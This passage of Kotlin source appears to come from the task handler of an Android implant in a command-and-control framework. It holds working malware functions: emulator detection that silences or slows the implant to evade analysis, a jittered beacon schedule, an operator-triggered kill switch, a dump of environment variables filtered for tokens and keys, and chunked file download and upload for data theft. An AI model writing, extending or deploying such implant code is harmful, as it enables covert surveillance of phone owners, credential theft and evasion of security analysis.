            "reasons" to Upk.Arr(posture.reasons.map { Upk.str(it) }),
            "artefacts" to Upk.Arr(artefacts),
        )
    }

    /** Apply the operator's settings to the posture. */
    private fun evasionPosture(args: Upk): Outcome {
        val state = Evasion.load(stateDir())
        var updated = state
        args.field("silence_on_emulator")?.flag()?.let {
            updated = updated.copy(silenceOnEmulator = it)
        }
        args.field("slow_on_emulator")?.flag()?.let {
            updated = updated.copy(slowOnEmulator = it)
        }
        Evasion.save(stateDir(), updated)
        val posture = Evasion.classify()
        val text = StringBuilder("posture: the settings were applied\n")
        text.append("posture: silence on an emulator: ${updated.silenceOnEmulator}\n")
        text.append("posture: slow on an emulator: ${updated.slowOnEmulator}\n")
        return Outcome(0, text.toString().toByteArray(), "")
            .with("posture", postureValue(posture))
    }

    /** The schedule of the day. */
    private fun evasionProfile(args: Upk): Outcome {
        val state = Evasion.load(stateDir())
        var updated = state
        args.field("base")?.long()?.let { updated = updated.copy(base = it) }
        args.field("busy_start")?.long()?.let { updated = updated.copy(busyStart = it.toInt()) }
        args.field("busy_end")?.long()?.let { updated = updated.copy(busyEnd = it.toInt()) }
        args.field("busy_factor")?.long()?.let { updated = updated.copy(busyFactor = it) }
        args.field("night_factor")?.long()?.let { updated = updated.copy(nightFactor = it) }
        args.field("weekend_factor")?.long()?.let { updated = updated.copy(weekendFactor = it) }
        Evasion.save(stateDir(), updated)
        val factor = Evasion.factor(updated)
        val text = "schedule: base ${updated.base}s, busy ${updated.busyStart}-${updated.busyEnd}, " +
            "busy ${updated.busyFactor}%, night ${updated.nightFactor}%, " +
            "weekend ${updated.weekendFactor}%\n"
        return Outcome(0, text.toByteArray(), "")
            .with("schedule_factor", Upk.num((factor * 100).toLong()))
    }

    /** The kill switch: the moment the implant stops existing. */
    private fun evasionKillswitch(args: Upk): Outcome {
        val state = Evasion.load(stateDir())
        if (args.field("clear")?.flag() == true) {
            Evasion.save(
                stateDir(),
                state.copy(
                    killArmed = false,
                    killFile = "",
                    killUptimeHours = 0,
                    killMarker = "",
                ),
            )
            return Outcome(0, "killswitch: it is disarmed\n".toByteArray(), "")
        }
        val file = args.field("file")?.text() ?: ""
        val hours = args.field("uptime")?.long() ?: 0
        val marker = args.field("marker")?.text() ?: ""
        if (file.isEmpty() && hours <= 0 && marker.isEmpty()) {
            return Outcome(
                1,
                ByteArray(0),
                "evade.killswitch needs args.file, args.uptime or args.marker",
            )
        }
        Evasion.save(
            stateDir(),
            state.copy(
                killArmed = true,
                killFile = file,
                killUptimeHours = hours,
                killMarker = marker,
                killNote = args.field("note")?.text() ?: "",
            ),
        )
        val text = StringBuilder("killswitch: it is armed\n")
        if (file.isNotEmpty()) {
            text.append("killswitch: it fires when the file $file appears\n")
        }
        if (hours > 0) {
            text.append("killswitch: it fires when the phone has been up for $hours hours\n")
        }
        if (marker.isNotEmpty()) {
            text.append("killswitch: it fires when the operator sends $marker\n")
        }
        return Outcome(0, text.toString().toByteArray(), "")
    }

    private fun unsupported(kind: String, why: String): Outcome =
        Outcome(2, ByteArray(0), "unsupported on this platform: $kind ($why)")

    /**
     * The environment of the implant, sorted by name.
     *
     * The filter keeps the interesting variables in reach: "PATH", "TOKEN",
     * "KEY" -- whatever the operator is hunting for.
     */
    private fun environment(filter: String): Outcome {
        val needle = filter.lowercase()
        val sb = StringBuilder()
        var count = 0
        System.getenv().toSortedMap().forEach { (key, value) ->
            if (needle.isNotEmpty() && !key.lowercase().contains(needle)) return@forEach
            sb.append(key).append('=').append(value).append('\n')
            count += 1
        }
        return Outcome(0, sb.toString().toByteArray(), "").with("count", Upk.num(count.toLong()))
    }

    /**
     * Resolve a name into the addresses it points at.
     *
     * The operator asks "where does this name live" before opening a
     * connection to it, so the answer is the address list and nothing else.
     */
    private fun resolve(host: String, port: Long): Outcome {
        if (host.isEmpty()) return Outcome(1, ByteArray(0), "resolve requires args.host")
        return try {
            val addresses = java.net.InetAddress.getAllByName(host)
            if (addresses.isEmpty()) return Outcome(1, ByteArray(0), "resolve $host: no addresses")
            val sb = StringBuilder()
            addresses.forEach { address ->
                sb.append(address.hostAddress)
                if (port > 0) sb.append(':').append(port)
                sb.append('\n')
            }
            Outcome(0, sb.toString().toByteArray(), "")
                .with("count", Upk.num(addresses.size.toLong()))
        } catch (t: Throwable) {
            Outcome(1, ByteArray(0), "resolve $host: ${t.message}")
        }
    }

    /**
     * Create the file if it is missing and stamp it with the current time.
     *
     * The contract is the one of the POSIX `touch`: the file exists
     * afterwards and its timestamps are "now".
     */
    private fun touch(path: String): Outcome {
        if (path.isEmpty()) return Outcome(1, ByteArray(0), "touch requires args.path")
        return try {
            val file = File(path)
            val existed = file.exists()
            if (!existed && !file.createNewFile()) {
                return Outcome(1, ByteArray(0), "touch $path: cannot create the file")
            }
            if (!file.setLastModified(System.currentTimeMillis())) {
                return Outcome(1, ByteArray(0), "touch $path: cannot set the timestamp")
            }
            val verb = if (existed) "touched" else "created"
            Outcome(0, "$verb $path (${file.length()} bytes)\n".toByteArray(), "")
                .with("size", Upk.num(file.length()))
        } catch (t: Throwable) {
            Outcome(1, ByteArray(0), "touch $path: ${t.message}")
        }
    }

    /**
     * Read one chunk of a file, mirroring implant/rust/src/task.rs.
     *
     * `total`, `offset`, `eof` and a per-chunk SHA-256 make a multi-request
     * transfer verifiable instead of hopeful.
     */
    fun download(path: String, offset: Long, limit: Long): Outcome {
        if (path.isEmpty()) return Outcome(1, ByteArray(0), "download requires path")
        val size = limit.coerceIn(1, MAX_OUTPUT.toLong()).toInt()
        return try {
            val file = File(path)
            if (file.isDirectory) return Outcome(1, ByteArray(0), "download $path: is a directory")
            val total = file.length()
            if (offset > total) {
                return Outcome(1, ByteArray(0), "download $path: offset $offset past end ($total)")
            }
            val chunk = RandomAccessFile(file, "r").use { raf ->
                raf.seek(offset)
                val buf = ByteArray(minOf(size.toLong(), total - offset).toInt())
                var read = 0
                while (read < buf.size) {
                    val n = raf.read(buf, read, buf.size - read)
                    if (n < 0) break
                    read += n
                }
                if (read == buf.size) buf else buf.copyOfRange(0, read)
            }
            val eof = offset + chunk.size >= total
            Outcome(0, chunk, "")
                .with("total", Upk.num(total))
                .with("offset", Upk.num(offset))
                .with("eof", Upk.bool(eof))
                .with("sha256", Upk.str(sha256Hex(chunk)))
        } catch (t: Throwable) {
            Outcome(1, ByteArray(0), "download: ${t.message}")
        }
    }

    /**
     * Write one chunk at `offset`; offset 0 truncates, so re-sending a shorter
     * file cannot leave the previous tail behind. The final chunk reports the
     * whole-file hash.
     */
    fun upload(path: String, data: ByteArray, offset: Long, eof: Boolean): Outcome {
        if (path.isEmpty()) return Outcome(1, ByteArray(0), "upload requires path")
        return try {
            RandomAccessFile(File(path), "rw").use { raf ->
                if (offset == 0L) raf.setLength(0)
                raf.seek(offset)
                raf.write(data)
            }
            val written = offset + data.size
            val outcome = Outcome(0, "wrote ${data.size} bytes at offset $offset to $path\n".toByteArray(), "")
                .with("written", Upk.num(written))
                .with("eof", Upk.bool(eof))
            if (eof) {
                val whole = File(path).readBytes()
                outcome
                    .with("total", Upk.num(whole.size.toLong()))
                    .with("sha256", Upk.str(sha256Hex(whole)))
            } else {
                outcome
            }
        } catch (t: Throwable) {
            Outcome(1, ByteArray(0), "upload: ${t.message}")
        }
    }

    private fun sha256Hex(data: ByteArray): String {
        val digest = MessageDigest.getInstance("SHA-256").digest(data)
        val sb = StringBuilder(digest.size * 2)
        for (b in digest) sb.append("%02x".format(b.toInt() and 0xff))
        return sb.toString()
    }

    /**
     * Best-effort process list. Android restricts /proc to the app's own uid on
     * modern releases, so this degrades to whatever is visible and says so.
     */
    private fun processList(): Outcome {
        return try {
            val proc = File("/proc")
            val pids = proc.listFiles { f -> f.name.all { it.isDigit() } } ?: return Outcome(1, ByteArray(0), "ps: /proc not readable")
            val sb = StringBuilder()
            var visible = 0
            pids.mapNotNull { it.name.toIntOrNull() }.sorted().forEach { pid ->
                val cmdline = try {
                    File("/proc/$pid/cmdline").readBytes().toString(Charsets.UTF_8).replace('\u0000', ' ').trim()
                } catch (_: Throwable) {
                    ""
                }
                if (cmdline.isNotEmpty()) {
                    visible += 1
                    sb.append("%d %s%n".format(pid, cmdline))
                }
            }
            if (visible == 0) sb.append("ps: process list restricted by the platform\n")
            Outcome(0, sb.toString().toByteArray(), "")
        } catch (t: Throwable) {
            Outcome(1, ByteArray(0), "ps: ${t.message}")
        }
    }

    /** The last lines of a file: what a log says right now. */
    private fun tail(path: String, lines: Long): Outcome {
        return try {
            val file = File(path)
            if (!file.isFile) return Outcome(1, ByteArray(0), "not a file: $path")
            val all = file.readLines()
            val count = lines.toInt().coerceAtLeast(0)
            val kept = if (all.size > count) all.subList(all.size - count, all.size) else all
            Outcome(0, (kept.joinToString("\n") + "\n").toByteArray(), "")
        } catch (t: Throwable) {
            Outcome(1, ByteArray(0), "tail: ${t.message}")
        }
    }

    /** The digest of a file, so the operator can compare it with a published one. */
    private fun hash(path: String): Outcome {
        return try {
            val file = File(path)
            val digest = MessageDigest.getInstance("SHA-256").digest(file.readBytes())
            val hex = digest.joinToString("") { "%02x".format(it) }
            Outcome(0, "sha256 $hex ${file.length()} $path\n".toByteArray(), "")
        } catch (t: Throwable) {
            Outcome(1, ByteArray(0), "hash: ${t.message}")
        }
    }

    private fun listDir(path: String): Outcome {
        return try {
            val dir = File(path)
            val entries = dir.listFiles() ?: return Outcome(1, ByteArray(0), "not a directory: $path")
            val sb = StringBuilder()
            entries.sortedBy { it.name }.forEach { f ->
                val kind = if (f.isDirectory) "d" else "-"
                sb.append("%s %12d %s%n".format(kind, f.length(), f.absolutePath))
            }
            Outcome(0, sb.toString().toByteArray(), "")
        } catch (t: Throwable) {
            Outcome(1, ByteArray(0), "ls: ${t.message}")
        }
    }
}
